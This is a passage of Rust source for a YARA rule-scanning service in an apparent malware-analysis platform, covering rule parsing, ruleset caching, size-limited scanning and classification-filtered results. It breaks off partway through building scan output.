use std::collections::BTreeMap;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, OnceLock, RwLock};

use async_trait::async_trait;
use chrono::{DateTime, Utc};
use gantry_markings::{ClassificationEngine, Preset};
use gantry_models::{
    SectionHeuristic, ServiceSpec, ServiceStage, Signature, SignatureStatus, Stats,
    DEFAULT_CLASSIFICATION,
};
use serde::Serialize;
use sha2::{Digest, Sha256};

use crate::cdr::recording_notes;
use crate::sdk::{
    heuristic_def, section_heuristic, service_spec, GantryService, ResultBuilder,
    ScanEngineAvailability, SectionBuilder, ServiceOutput, ServiceRequest,
};
use crate::yara_condition::{Answer, Condition, Subject};
use crate::yara_strings::{
    next_char_len, parse_quoted_bytes, parse_strings_section, read_ident, skip_ws, Patterns,
};
pub use crate::yara_strings::{HexToken, StringPatternKind, YaraStringDef};

const SERVICE_NAME: &str = "YaraScanner";
const SERVICE_VERSION: &str = "0.1.0";
/// Matches kept per string, unless a rule counts further than this.
const MAX_MATCHES_PER_STRING: usize = 50;
const MAX_COUNTED_MATCHES: usize = 10_000;
const MAX_RULES_PER_SOURCE: usize = 500;
const MAX_RULES_PER_RULESET: usize = 5_000;
const MAX_TOTAL_STRINGS_PER_RULESET: usize = 25_000;
const MAX_YARA_SCAN_BYTES: usize = 32 * 1024 * 1024;
const MIN_YARA_SCORE: i32 = 0;
const MAX_YARA_SCORE: i32 = 2000;

/// Parsed YARA metadata value.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum MetaValue {
    Str(String),
    Int(i64),
    Bool(bool),
}

/// A parsed YARA rule ready for evaluation.
#[derive(Debug, Clone)]
pub struct YaraRule {
    pub name: String,
    pub tags: Vec<String>,
    pub meta: BTreeMap<String, MetaValue>,
    pub strings: Vec<YaraStringDef>,
    pub condition: String,
    /// Only there for other rules in the same source to refer to.
    pub is_private: bool,
    /// Rules in the same source only match if this one does.
    pub is_global: bool,
}

/// Single match offset & snippet for a YARA string identifier.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StringMatch {
    pub id: String,
    pub offset: usize,
    pub length: usize,
    pub snippet: String,
}

/// Result of matching a single YARA rule against a byte buffer.
#[derive(Debug, Clone)]
pub struct RuleMatch {
    pub rule: YaraRule,
    pub matches: Vec<StringMatch>,
}

#[derive(Debug, Serialize)]
struct YaraMatchRow {
    identifier: String,
    offset: String,
    length: usize,
    snippet: String,
}

type RulesetCache = RwLock<Option<(u64, Arc<CompiledYaraRuleset>)>>;

/// Pure-Rust YARA scanning service evaluating deployed `Signature` rules.
///
/// Caches a pre-compiled [`CompiledYaraRuleset`] (parsed rules, pre-compiled
/// regexes, pre-tokenized conditions, and a single-pass Aho-Corasick prefilter)
/// keyed by a deterministic fingerprint of the deployed YARA signatures.
#[derive(Debug, Default, Clone)]
pub struct YaraScannerService {
    cache: Arc<RulesetCache>,
    compile_count: Arc<AtomicU64>,
    markings: Option<Arc<ClassificationEngine>>,
}

impl YaraScannerService {
    pub fn new() -> Self {
        Self::default()
    }

    /// Construct a `YaraScannerService` using an explicit [`ClassificationEngine`] to filter
    /// deployed signatures against each submission's classification clearance.
    pub fn with_markings(markings: Arc<ClassificationEngine>) -> Self {
        Self {
            cache: Arc::new(RwLock::new(None)),
            compile_count: Arc::new(AtomicU64::new(0)),
            markings: Some(markings),
        }
    }

    /// Returns how many times this scanner instance has compiled a YARA ruleset.
    pub fn compile_count(&self) -> u64 {
        self.compile_count.load(Ordering::Relaxed)
    }

    async fn get_or_compile_ruleset_async(
        &self,
        signatures: Vec<Signature>,
    ) -> anyhow::Result<Arc<CompiledYaraRuleset>> {
        let fingerprint = compute_signatures_fingerprint(&signatures);

        {
            let guard = self.cache.read().unwrap_or_else(|e| e.into_inner());
            if let Some((cached_fp, ref ruleset)) = *guard {
                if cached_fp == fingerprint {
                    return Ok(Arc::clone(ruleset));
                }
            }
        }

        // Compile off the Tokio worker pool without holding the RwLock across compilation.
        let compiled = tokio::task::spawn_blocking(move || {
            Arc::new(CompiledYaraRuleset::compile_signatures(&signatures))
        })
        .await
        .map_err(|e| anyhow::anyhow!("YARA ruleset compilation task failed: {e}"))?;

        let mut guard = self.cache.write().unwrap_or_else(|e| e.into_inner());
        if let Some((cached_fp, ref ruleset)) = *guard {
            if cached_fp == fingerprint {
                return Ok(Arc::clone(ruleset));
            }
        }
        self.compile_count.fetch_add(1, Ordering::Relaxed);
        *guard = Some((fingerprint, Arc::clone(&compiled)));
        Ok(compiled)
    }
}

fn is_signature_accessible_for_submission(
    submission_cls: &str,
    sig_cls: &str,
    custom_engine: Option<&ClassificationEngine>,
) -> bool {
    if submission_cls.trim().is_empty() || sig_cls.trim().is_empty() {
        return false;
    }
    if let Some(engine) = custom_engine {
        return engine
            .is_accessible(submission_cls, sig_cls)
            .unwrap_or(false);
    }
    let [primary, fallback] = Preset::engines();
    match primary.is_accessible(submission_cls, sig_cls) {
        Ok(allowed) => allowed,
        Err(_) => fallback
            .is_accessible(submission_cls, sig_cls)
            .unwrap_or(false),
    }
}

fn is_deployed_yara_signature(sig: &Signature) -> bool {
    sig.status == SignatureStatus::Deployed
        && (sig.sig_type.is_empty() || sig.sig_type.eq_ignore_ascii_case("yara"))
}

fn update_len_prefixed(hasher: &mut Sha256, bytes: &[u8]) {
    hasher.update((bytes.len() as u64).to_le_bytes());
    hasher.update(bytes);
}

/// Compute a fast deterministic `u64` cache fingerprint over all deployed YARA signatures.
pub fn compute_signatures_fingerprint(signatures: &[Signature]) -> u64 {
    let mut hasher = Sha256::new();
    let mut count = 0u64;
    for sig in signatures {
        if !is_deployed_yara_signature(sig) {
            continue;
        }
        count += 1;
        update_len_prefixed(&mut hasher, sig.id.as_bytes());
        update_len_prefixed(&mut hasher, sig.name.as_bytes());
        hasher.update(sig.last_modified.timestamp().to_le_bytes());
        hasher.update(sig.last_modified.timestamp_subsec_nanos().to_le_bytes());
        let status_tag: u8 = match sig.status {
            SignatureStatus::Deployed => 1,
            SignatureStatus::Noisy => 2,
            SignatureStatus::Disabled => 3,
        };
        hasher.update([status_tag]);
        update_len_prefixed(&mut hasher, sig.data.as_bytes());
        update_len_prefixed(&mut hasher, sig.source.as_bytes());
        update_len_prefixed(&mut hasher, sig.classification.as_bytes());
        match &sig.description {
            Some(desc) => {
                hasher.update([1u8]);
                update_len_prefixed(&mut hasher, desc.as_bytes());
            }
            None => hasher.update([0u8]),
        }
    }
    hasher.update(count.to_le_bytes());
    let digest = hasher.finalize();
    u64::from_le_bytes([
        digest[0], digest[1], digest[2], digest[3], digest[4], digest[5], digest[6], digest[7],
    ])
}

#[derive(Debug, Clone)]
struct CompiledSignatureMeta {
    /// `None` for rules that are no signature.
    id: Option<String>,
    source: String,
    classification: String,
    description: Option<String>,
}

impl Default for CompiledSignatureMeta {
    fn default() -> Self {
        Self {
            id: None,
            source: "yara".to_string(),
            classification: DEFAULT_CLASSIFICATION.to_string(),
            description: None,
        }
    }
}

struct ScanOutcome {
    hits: Vec<(RuleMatch, CompiledSignatureMeta)>,
    truncated: bool,
    truncation_reasons: Vec<String>,
}

#[derive(Debug)]
struct CompiledRule {
    rule: YaraRule,
    sig_meta: CompiledSignatureMeta,
    /// Rules of one source have the same number.
    source: usize,
    condition: Result<Condition, String>,
    /// The numbers of its strings.
    strings: std::ops::Range<usize>,
}

/// Rules that are ready to be used: parsed conditions, and the strings of all of them prepared for
/// one pass over a file.
#[derive(Debug)]
pub struct CompiledYaraRuleset {
    rules: Vec<CompiledRule>,
    patterns: Patterns,
    /// Deployed rules or patterns that will never match, so a scan does not cover them.
    unusable: Vec<String>,
}

impl CompiledYaraRuleset {
    /// Compile already-parsed [`YaraRule`]s of one source into a reusable ruleset.
    pub fn compile(rules: Vec<YaraRule>) -> Self {
        Self::compile_entries(vec![(rules, CompiledSignatureMeta::default())], Vec::new())
    }

    /// Parse and compile all deployed YARA [`Signature`]s into a reusable ruleset.
    pub fn compile_signatures(signatures: &[Signature]) -> Self {
        let mut entries = Vec::new();
        let mut unusable = Vec::new();
        for sig in signatures {
            if !is_deployed_yara_signature(sig) {
                continue;
            }
            let parsed = match parse_yara_rules(&sig.data) {
                Ok(r) => r,
                Err(e) => {
                    tracing::warn!(
                        signature = %sig.name,
                        error = %e,
                        "skipping malformed YARA signature"
                    );
                    unusable.push(format!("signature '{}' could not be read", sig.name));
                    continue;
                }
            };
            let meta = CompiledSignatureMeta {
                id: Some(sig.id.clone()),
                source: sig.source.clone(),
                classification: sig.classification.clone(),
                description: sig.description.clone(),
            };
            entries.push((parsed, meta));
        }
        Self::compile_entries(entries, unusable)
    }

    fn compile_entries(
        sources: Vec<(Vec<YaraRule>, CompiledSignatureMeta)>,
        mut unusable: Vec<String>,
    ) -> Self {
        let mut patterns = Patterns::default();
        let mut total_strings = 0usize;
        let mut compiled_rules: Vec<CompiledRule> = Vec::new();
        let rules = sources
            .into_iter()
            .enumerate()
            .flat_map(|(source, (rules, meta))| {
                rules.into_iter().map(move |r| (source, r, meta.clone()))
            });

        let mut earlier_names = (0, Vec::new());
        for (source, rule, sig_meta) in rules {
            if compiled_rules.len() >= MAX_RULES_PER_RULESET {
                unusable.push(format!(
                    "rules after the first {MAX_RULES_PER_RULESET} were left out"
                ));
                break;
            }
            if total_strings.saturating_add(rule.strings.len()) > MAX_TOTAL_STRINGS_PER_RULESET {
                unusable.push(format!(
                    "rule '{}' is over the limit of {MAX_TOTAL_STRINGS_PER_RULESET} strings",
                    rule.name
                ));
                continue;
            }
            total_strings = total_strings.saturating_add(rule.strings.len());

            if earlier_names.0 != source {
                earlier_names = (source, Vec::new());
            }
            let condition = parse_condition(&rule, &earlier_names.1);
            earlier_names.1.push(rule.name.clone());
            // One more than is counted, so that `#a > 60` and `#a == 60` can be told apart.
            let limit = condition
                .as_ref()
                .map_or(0, |c| c.counts_to.saturating_add(1))
                .clamp(MAX_MATCHES_PER_STRING, MAX_COUNTED_MATCHES);
            let mut numbers = None;
            for def in &rule.strings {
                let (number, problem) = patterns.add(def, limit);
                numbers = Some((numbers.map_or(number, |(first, _)| first), number + 1));
                if let Some(problem) = problem {
                    unusable.push(format!(
                        "rule '{}' has a string that cannot be used ({}: {problem})",
                        rule.name, def.id
                    ));
                }
            }
            let (first, end) = numbers.unwrap_or((0, 0));
            compiled_rules.push(CompiledRule {
                rule,
                sig_meta,
                source,
                condition,
                strings: first..end,
            });
        }
        if let Err(problem) = patterns.build() {
            unusable.push(problem);
        }
        for problem in &unusable {
            tracing::warn!(%problem, "a deployed YARA rule cannot be used in full");
        }

        Self {
            rules: compiled_rules,
            patterns,
            unusable,
        }
    }

    /// Number of compiled YARA rules in this ruleset.
    pub fn rule_count(&self) -> usize {
        self.rules.len()
    }

    /// Number of different texts that are looked for in one pass.
    pub fn literal_pattern_count(&self) -> usize {
        self.patterns.literal_count()
    }

    /// Number of pre-compiled regex patterns stored in this ruleset.
    pub fn regex_count(&self) -> usize {
        self.patterns.regex_count()
    }

    /// Scan `data` against every compiled rule in this ruleset.
    pub fn scan(&self, data: &[u8]) -> Vec<RuleMatch> {
        self.scan_and_doubts(data).0
    }

    /// Like `scan`, and why more rules may match than were found, if so.
    pub fn scan_and_doubts(&self, data: &[u8]) -> (Vec<RuleMatch>, Vec<String>) {
        let outcome = self.scan_with_meta_filtered(data, |_| true);
        let hits = outcome.hits.into_iter().map(|(hit, _)| hit).collect();
        (hits, outcome.truncation_reasons)
    }

    fn scan_with_meta_filtered<F>(&self, data: &[u8], allow_rule: F) -> ScanOutcome
    where
        F: Fn(&CompiledSignatureMeta) -> bool,
    {
        let file_size = data.len();
        let mut reasons: Vec<String> = self.unusable.clone();
        // The pictures of a long video say nothing. What else is in it is looked at in full.
        let is_long = data.len() > MAX_YARA_SCAN_BYTES;
        let notes = if is_long { recording_notes(data) } else { None };
        let with_notes = notes.filter(|notes| notes.len() <= MAX_YARA_SCAN_BYTES / 2);
        let with_notes = with_notes.map(|notes| {
            let start = &data[..MAX_YARA_SCAN_BYTES - notes.len()];
            [start, notes.as_slice()].concat()
        });
        let data = match &with_notes {
            Some(data) => data.as_slice(),
            None if is_long => {
                reasons.push(format!(
                    "the file has {file_size} bytes, and only the first {MAX_YARA_SCAN_BYTES} were scanned"
                ));
                &data[..MAX_YARA_SCAN_BYTES]
            }
            None => data,
        };

        let is_allowed: Vec<bool> = self.rules.iter().map(|r| allow_rule(&r.sig_meta)).collect();
        let mut is_wanted = vec![false; self.patterns.len()];
        for (rule, is_allowed) in self.rules.iter().zip(&is_allowed) {
            is_wanted[rule.strings.clone()].fill(*is_allowed);
        }
        let (matches, is_complete) = self.patterns.find(data, |string| is_wanted[string]);
        if !is_complete {
            reasons.push("looking for the strings of the rules took too long".to_string());
        }

        let mut answers: Vec<Answer> = Vec::with_capacity(self.rules.len());
        let mut source_start = 0;
        for (index, (compiled, is_allowed)) in self.rules.iter().zip(&is_allowed).enumerate() {
            if index > 0 && self.rules[index - 1].source != compiled.source {
                source_start = index;
            }
            let answer = if *is_allowed {
                let subject = Subject {
                    data,
                    file_size,
                    matches: &matches[compiled.strings.clone()],
                    earlier_rules: &answers[source_start..],
                };
                let evaluated = compiled.condition.as_ref().map_err(String::clone);
                evaluated.and_then(|condition| condition.evaluate(&subject))
            } else {
                Ok(Answer::No)
            };
            answers.push(answer.unwrap_or_else(|problem| {
                reasons.push(format!(
                    "rule '{}' could not be evaluated: {problem}",
                    compiled.rule.name
                ));
                // Reported above. It must not make other rules match.
                Answer::No
            }));
        }

        // A global rule decides for all rules of its source.
        for (index, compiled) in self.rules.iter().enumerate() {
            if !compiled.rule.is_global || !is_allowed[index] || answers[index] == Answer::Yes {
                continue;
            }
            let decided = answers[index];
            for (other, answer) in self.rules.iter().zip(&mut answers) {
                if other.source == compiled.source && *answer != Answer::No {
                    *answer = decided;
                }
            }
        }

        let mut hits = Vec::new();
        for (compiled, answer) in self.rules.iter().zip(&answers) {
            if compiled.rule.is_private {
                continue;
            }
            match answer {
                Answer::No => {}
                Answer::Unsure => reasons.push(format!(
                    "rule '{}' needs more matches than are kept",
                    compiled.rule.name
                )),
                Answer::Yes => {
                    let mut found = Vec::new();
                    let strings = compiled.rule.strings.iter();
                    for (def, matches) in strings.zip(&matches[compiled.strings.clone()]) {
                        if def.private {
                            continue;
                        }
                        found.extend(matches.found.iter().map(|&(offset, length)| StringMatch {
                            id: def.id.clone(),
                            offset,
                            length,
                            snippet: format_snippet(data, offset, length),
                        }));
                    }
                    found.sort_by_key(|m| m.offset);
                    let hit = RuleMatch {
                        rule: compiled.rule.clone(),
                        matches: found,
                    };
                    hits.push((hit, compiled.sig_meta.clone()));
                }
            }
        }

        ScanOutcome {
            hits,
            truncated: !reasons.is_empty(),
            truncation_reasons: reasons,
        }
    }
}

fn parse_condition(rule: &YaraRule, earlier_rules: &[String]) -> Result<Condition, String> {
    let strings: Vec<String> = rule.strings.iter().map(|s| s.id.clone()).collect();
    Condition::parse(&rule.condition, &strings, earlier_rules)
}

/// Strip `//` and `/* ... */` comments outside quoted strings and `/regex/` literals.
/// Safely preserves multi-byte UTF-8 characters without splitting char boundaries.
fn strip_comments(src: &str) -> String {
    let bytes = src.as_bytes();
    let len = bytes.len();
    let mut out = String::with_capacity(len);
    let mut i = 0;
    let mut in_str = false;
    let mut in_regex = false;

    while i < len {
        let b = bytes[i];
        if b >= 0x80 {
            let clen = next_char_len(src, i);
            if let Some(chunk) = src.get(i..i + clen) {
                out.push_str(chunk);
            }
            i += clen;
            continue;
        }
        if in_str {
            out.push(b as char);
            if b == b'\\' && i + 1 < len {
                i += 1;
                let clen = next_char_len(src, i);
                if let Some(chunk) = src.get(i..i + clen) {
                    out.push_str(chunk);
                }
                i += clen;
                continue;
            }
            if b == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        if in_regex {
            out.push(b as char);
            if b == b'\\' && i + 1 < len {
                i += 1;
                let clen = next_char_len(src, i);
                if let Some(chunk) = src.get(i..i + clen) {
                    out.push_str(chunk);
                }
                i += clen;
                continue;
            }
            if b == b'/' {
                in_regex = false;
            }
            i += 1;
            continue;
        }
        if b == b'"' {
            in_str = true;
            out.push('"');
            i += 1;
            continue;
        }
        if b == b'/' && i + 1 < len && bytes[i + 1] == b'/' {
            i += 2;
            while i < len && bytes[i] != b'\n' {
                i += next_char_len(src, i);
            }
            continue;
        }
        if b == b'/' && i + 1 < len && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < len && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    out.push('\n');
                    i += 1;
                } else {
                    i += next_char_len(src, i);
                }
            }
            if i + 1 < len && bytes[i] == b'*' && bytes[i + 1] == b'/' {
                i += 2;
            } else {
                i = len;
            }
            continue;
        }
        // Heuristic for entering regex literal: `/` immediately after `=` (ignoring whitespace)
        if b == b'/' {
            let prev = out.trim_end().as_bytes().last().copied();
            if prev == Some(b'=') {
                in_regex = true;
            }
            out.push('/');
            i += 1;
            continue;
        }
        out.push(b as char);
        i += 1;
    }
    out
}

/// Parse one or more YARA rules from source text.
pub fn parse_yara_rules(source: &str) -> Result<Vec<YaraRule>, String> {
    let cleaned = strip_comments(source);
    let bytes = cleaned.as_bytes();
    let len = bytes.len();
    let mut pos = 0usize;
    let mut rules = Vec::new();

    while pos < len {
        skip_ws(bytes, &mut pos);
        if pos >= len {
            break;
        }
        let (mut is_private, mut is_global) = (false, false);
        let kw = loop {
            skip_ws(bytes, &mut pos);
            match read_ident(&cleaned, &mut pos).as_deref() {
                Some("private") => is_private = true,
                Some("global") => is_global = true,
                Some("import") => {
                    // Conditions that use a module are refused. A rule that does not need it works.
                    skip_ws(bytes, &mut pos);
                    parse_quoted_bytes(&cleaned, &mut pos)?;
                }
                Some(word) => break word.to_string(),
                None if pos >= len && rules.is_empty() => return Ok(rules),
                None => return Err(format!("expected 'rule' at byte {pos}")),
            }
        };
        if kw != "rule" {
            return Err(format!("expected 'rule', found '{kw}' at byte {pos}"));
        }
        skip_ws(bytes, &mut pos);
        let name = read_ident(&cleaned, &mut pos)
            .ok_or_else(|| format!("expected rule name at byte {pos}"))?;

        let mut tags = Vec::new();
        skip_ws(bytes, &mut pos);
        if pos < len && bytes[pos] == b':' {
            pos += 1;
            loop {
                skip_ws(bytes, &mut pos);
                if pos >= len || bytes[pos] == b'{' {
                    break;
                }
                if let Some(tag) = read_ident(&cleaned, &mut pos) {
                    tags.push(tag);
                } else {
                    break;
                }
            }
        }

        skip_ws(bytes, &mut pos);
        if pos >= len || bytes[pos] != b'{' {
            return Err(format!("expected '{{' for rule '{name}'"));
        }
        let body_start = pos + 1;
        let body_end = find_matching_brace(&cleaned, pos)
            .ok_or_else(|| format!("unclosed '{{' in rule '{name}'"))?;
        pos = body_end + 1;

        let body = &cleaned[body_start..body_end];
        if rules.len() >= MAX_RULES_PER_SOURCE {
            return Err(format!(
                "YARA source exceeds maximum rule limit ({MAX_RULES_PER_SOURCE})"
            ));
        }
        let mut rule = parse_rule_body(name, tags, body)?;
        if rules.iter().any(|r: &YaraRule| r.name == rule.name) {
            return Err(format!("rule '{}' is defined twice", rule.name));
        }
        (rule.is_private, rule.is_global) = (is_private, is_global);
        rules.push(rule);
    }

    Ok(rules)
}

fn find_matching_brace(s: &str, open_pos: usize) -> Option<usize> {
    let bytes = s.as_bytes();
    let mut depth = 0usize;
    let mut i = open_pos;
    let mut in_str = false;
    let mut in_regex = false;

    while i < bytes.len() {
        let b = bytes[i];
        if b >= 0x80 {
            i += next_char_len(s, i);
            continue;
        }
        if in_str {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 1;
                i += next_char_len(s, i);
                continue;
            }
            if b == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        if in_regex {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 1;
                i += next_char_len(s, i);
                continue;
            }
            if b == b'/' {
                in_regex = false;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' => in_str = true,
            b'/' => {
                // Check if preceded by '=' (ignoring whitespace)
                if s.get(..i)
                    .map(|p| p.trim_end().ends_with('='))
                    .unwrap_or(false)
                {
                    in_regex = true;
                }
            }
            b'{' => depth += 1,
            b'}' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

fn parse_rule_body(name: String, tags: Vec<String>, body: &str) -> Result<YaraRule, String> {
    let mut meta_slice = "";
    let mut strings_slice = "";
    let mut cond_slice = "";

    // Find top-level section headers: meta:, strings:, condition:
    let headers = find_section_headers(body);
    for idx in 0..headers.len() {
        let (kind, content_start) = headers[idx];
        let content_end = if idx + 1 < headers.len() {
            headers[idx + 1].1 - headers[idx + 1].0.len() - 1
        } else {
            body.len()
        };
        let slice = body[content_start..content_end].trim();
        match kind {
            "meta" => meta_slice = slice,
            "strings" => strings_slice = slice,
            "condition" => cond_slice = slice,
            _ => {}
        }
    }

    if cond_slice.is_empty() {
        return Err(format!("rule '{name}' missing condition section"));
    }

    let meta = parse_meta_section(meta_slice);
    let strings =
        parse_strings_section(strings_slice).map_err(|e| format!("rule '{name}': {e}"))?;

    Ok(YaraRule {
        name,
        tags,
        meta,
        strings,
        condition: cond_slice.to_string(),
        is_private: false,
        is_global: false,
    })
}

fn find_section_headers(body: &str) -> Vec<(&'static str, usize)> {
    let mut found = Vec::new();
    let bytes = body.as_bytes();
    let len = bytes.len();
    let mut i = 0;
    let mut in_str = false;
    let mut in_regex = false;
    let mut brace_depth = 0usize;

    while i < len {
        let b = bytes[i];
        if b >= 0x80 {
            i += next_char_len(body, i);
            continue;
        }
        if in_str {
            if b == b'\\' && i + 1 < len {
                i += 1;
                i += next_char_len(body, i);
                continue;
            }
            if b == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        if in_regex {
            if b == b'\\' && i + 1 < len {
                i += 1;
                i += next_char_len(body, i);
                continue;
            }
            if b == b'/' {
                in_regex = false;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' => {
                in_str = true;
                i += 1;
                continue;
            }
            b'/' if body
                .get(..i)
                .map(|p| p.trim_end().ends_with('='))
                .unwrap_or(false) =>
            {
                in_regex = true;
                i += 1;
                continue;
            }
            b'{' => {
                brace_depth += 1;
                i += 1;
                continue;
            }
            b'}' => {
                brace_depth = brace_depth.saturating_sub(1);
                i += 1;
                continue;
            }
            _ => {}
        }

        if brace_depth == 0 {
            let at_boundary =
                i == 0 || (!bytes[i - 1].is_ascii_alphanumeric() && bytes[i - 1] != b'_');
            if at_boundary {
                let mut matched_kw = false;
                for &(kw, label) in &[
                    ("meta:", "meta"),
                    ("strings:", "strings"),
                    ("condition:", "condition"),
                ] {
                    if bytes[i..].starts_with(kw.as_bytes()) {
                        found.push((label, i + kw.len()));
                        i += kw.len();
                        matched_kw = true;
                        break;
                    }
                }
                if matched_kw {
                    continue;
                }
            }
        }
        i += 1;
    }
    found
}

fn parse_meta_section(src: &str) -> BTreeMap<String, MetaValue> {
    let mut map = BTreeMap::new();
    let bytes = src.as_bytes();
    let mut pos = 0;
    while pos < bytes.len() {
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() {
            break;
        }
        let Some(key) = read_ident(src, &mut pos) else {
            pos += next_char_len(src, pos);
            continue;
        };
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() || bytes[pos] != b'=' {
            continue;
        }
        pos += 1;
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() {
            break;
        }
        if bytes[pos] == b'"' {
            if let Ok(raw) = parse_quoted_bytes(src, &mut pos) {
                map.insert(
                    key,
                    MetaValue::Str(String::from_utf8_lossy(&raw).into_owned()),
                );
            }
        } else {
            let start = pos;
            while pos < bytes.len() && !bytes[pos].is_ascii_whitespace() {
                pos += next_char_len(src, pos);
            }
            let tok = src.get(start..pos).unwrap_or("");
            if tok == "true" {
                map.insert(key, MetaValue::Bool(true));
            } else if tok == "false" {
                map.insert(key, MetaValue::Bool(false));
            } else if let Ok(n) = tok.parse::<i64>() {
                map.insert(key, MetaValue::Int(n));
            } else {
                map.insert(key, MetaValue::Str(tok.to_string()));
            }
        }
    }
    map
}

fn format_snippet(data: &[u8], offset: usize, len: usize) -> String {
    let end = offset.saturating_add(len).min(data.len());
    let slice = &data[offset..end];
    let max_preview = slice.len().min(80);
    let printable = slice[..max_preview]
        .iter()
        .filter(|&&b| (0x20..=0x7E).contains(&b))
        .count();
    if max_preview > 0 && printable * 10 >= max_preview * 7 {
        let mut s: String = slice[..max_preview]
            .iter()
            .map(|&b| {
                if (0x20..=0x7E).contains(&b) {
                    b as char
                } else {
                    '.'
                }
            })
            .collect();
        if slice.len() > max_preview {
            s.push_str("...");
        }
        s
    } else {
        let hex_preview: Vec<String> = slice[..slice.len().min(24)]
            .iter()
            .map(|b| format!("{b:02X}"))
            .collect();
        hex_preview.join(" ")
    }
}

/// Check that this engine can use a rule, so an unsupported one is refused when it is added rather
/// than failing quietly on every scan.
pub fn check_rule(rule: &YaraRule) -> Result<(), String> {
    check_rules(std::slice::from_ref(rule))
}

/// Check the rules of one source, which can refer to each other.
pub fn check_rules(rules: &[YaraRule]) -> Result<(), String> {
    let mut names: Vec<String> = Vec::new();
    for rule in rules {
        let mut patterns = Patterns::default();
        for def in &rule.strings {
            if let (_, Some(problem)) = patterns.add(def, MAX_MATCHES_PER_STRING) {
                return Err(format!(
                    "rule '{}': string {} cannot be used: {problem}",
                    rule.name, def.id
                ));
            }
        }
        parse_condition(rule, &names).map_err(|e| format!("rule '{}': {e}", rule.name))?;
        names.push(rule.name.clone());
    }
    if !rules.is_empty() && rules.iter().all(|r| r.is_private || r.is_global) {
        return Err(format!(
            "rule '{}' is private or global, which only says something about other rules in the same signature",
            rules[0].name
        ));
    }
    Ok(())
}

/// Evaluate a single parsed `YaraRule` against `data`, returning `Some(RuleMatch)` if matched.
pub fn evaluate_rule(rule: &YaraRule, data: &[u8]) -> Result<Option<RuleMatch>, String> {
    check_rule(rule)?;
    Ok(CompiledYaraRuleset::compile(vec![rule.clone()])
        .scan(data)
        .pop())
}

fn meta_str<'a>(meta: &'a BTreeMap<String, MetaValue>, keys: &[&str]) -> Option<&'a str> {
    for &k in keys {
        if let Some(MetaValue::Str(s)) = meta.get(k) {
            if !s.trim().is_empty() {
                return Some(s.trim());
            }
        }
    }
    None
}

fn meta_score(meta: &BTreeMap<String, MetaValue>) -> i32 {
    match meta.get("score") {
        Some(MetaValue::Int(n)) => {
            (*n).clamp(i64::from(MIN_YARA_SCORE), i64::from(MAX_YARA_SCORE)) as i32
        }
        Some(MetaValue::Str(s)) => s
            .trim()
            .parse::<i64>()
            .map(|n| n.clamp(i64::from(MIN_YARA_SCORE), i64::from(MAX_YARA_SCORE)) as i32)
            .unwrap_or(500),
        _ => 500,
    }
}

fn meta_attack_ids(meta: &BTreeMap<String, MetaValue>) -> Vec<String> {
    let Some(raw) = meta_str(meta, &["mitre_attack", "attack_id", "mitre_attck"]) else {
        return Vec::new();
    };
    raw.split(|c: char| c == ',' || c.is_whitespace() || c == ';')
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| s.to_ascii_uppercase())
        .collect()
}

#[async_trait]
impl GantryService for YaraScannerService {
    fn spec(&self) -> ServiceSpec {
        service_spec(
            SERVICE_NAME,
            SERVICE_VERSION,
            "Pure-Rust YARA rule engine scanning files against all deployed detection signatures.",
            "Antivirus",
            ServiceStage::Core,
            ".*",
            Some("empty|metadata/.*"),
            30,
            false,
            Vec::new(),
            vec![
                heuristic_def(
                    SERVICE_NAME,
                    "YARA-1",
                    "YARA Signature Match",
                    "File matched one or more deployed YARA detection signatures.",
                    "*",
                    500,
                    Some(2000),
                    &[],
                ),
                heuristic_def(
                    SERVICE_NAME,
                    "YARA-2",
                    "YARA Scan Truncated / Safety Limit Reached",
                    "YARA scan hit a size or complexity budget limit; results may be incomplete.",
                    "*",
                    0,
                    Some(0),
                    &[],
                ),
            ],
        )
    }

    fn scan_engine(
        &self,
        _classification: &str,
        _settings: &BTreeMap<String, serde_json::Value>,
    ) -> Option<ScanEngineAvailability> {
        Some(ScanEngineAvailability::Ready)
    }

    async fn execute(&self, req: &ServiceRequest) -> anyhow::Result<ServiceOutput> {
        if req.file_bytes.is_empty() {
            return Ok(ServiceOutput::default());
        }

        let signatures = req.signatures.deployed_signatures();
        let ruleset = self.get_or_compile_ruleset_async(signatures).await?;

        let bytes = Arc::clone(&req.file_bytes);
        let submission_cls = req.file_info.classification.clone();
        let markings = self.markings.clone();

        let scan_outcome = tokio::task::spawn_blocking(move || {
            ruleset.scan_with_meta_filtered(&bytes, |sig_meta| {
                is_signature_accessible_for_submission(
                    &submission_cls,
                    &sig_meta.classification,
                    markings.as_deref(),
                )
            })
        })
        .await
        .map_err(|e| anyhow::anyhow!("YARA scan task failed: {e}"))?;

        let mut out = ResultBuilder::new();

        for (hit, sig_meta) in scan_outcome.hits {
            let score = meta_score(&hit.rule.meta);
            let attack_ids = meta_attack_ids(&hit.rule.meta);
            let attack_refs: Vec<&str> = attack_ids.iter().map(String::as_str).collect();
            let description = meta_str(&hit.rule.meta, &["description"])
                .map(str::to_string)
                .or_else(|| sig_meta.description.clone())
                .unwrap_or_else(|| format!("Matched YARA rule {}", hit.rule.name));

            let sig_tag = format!("{}.{}", sig_meta.source, hit.rule.name);
            let mut sigs = BTreeMap::new();
            sigs.insert(sig_tag.clone(), hit.matches.len().max(1) as u32);

            let rows: Vec<YaraMatchRow> = hit
                .matches
                .iter()
                .take(50)
                .map(|m| YaraMatchRow {
                    identifier: m.id.clone(),
                    offset: format!("0x{:X}", m.offset),
                    length: m.length,
                    snippet: m.snippet.clone(),
                })
                .collect();

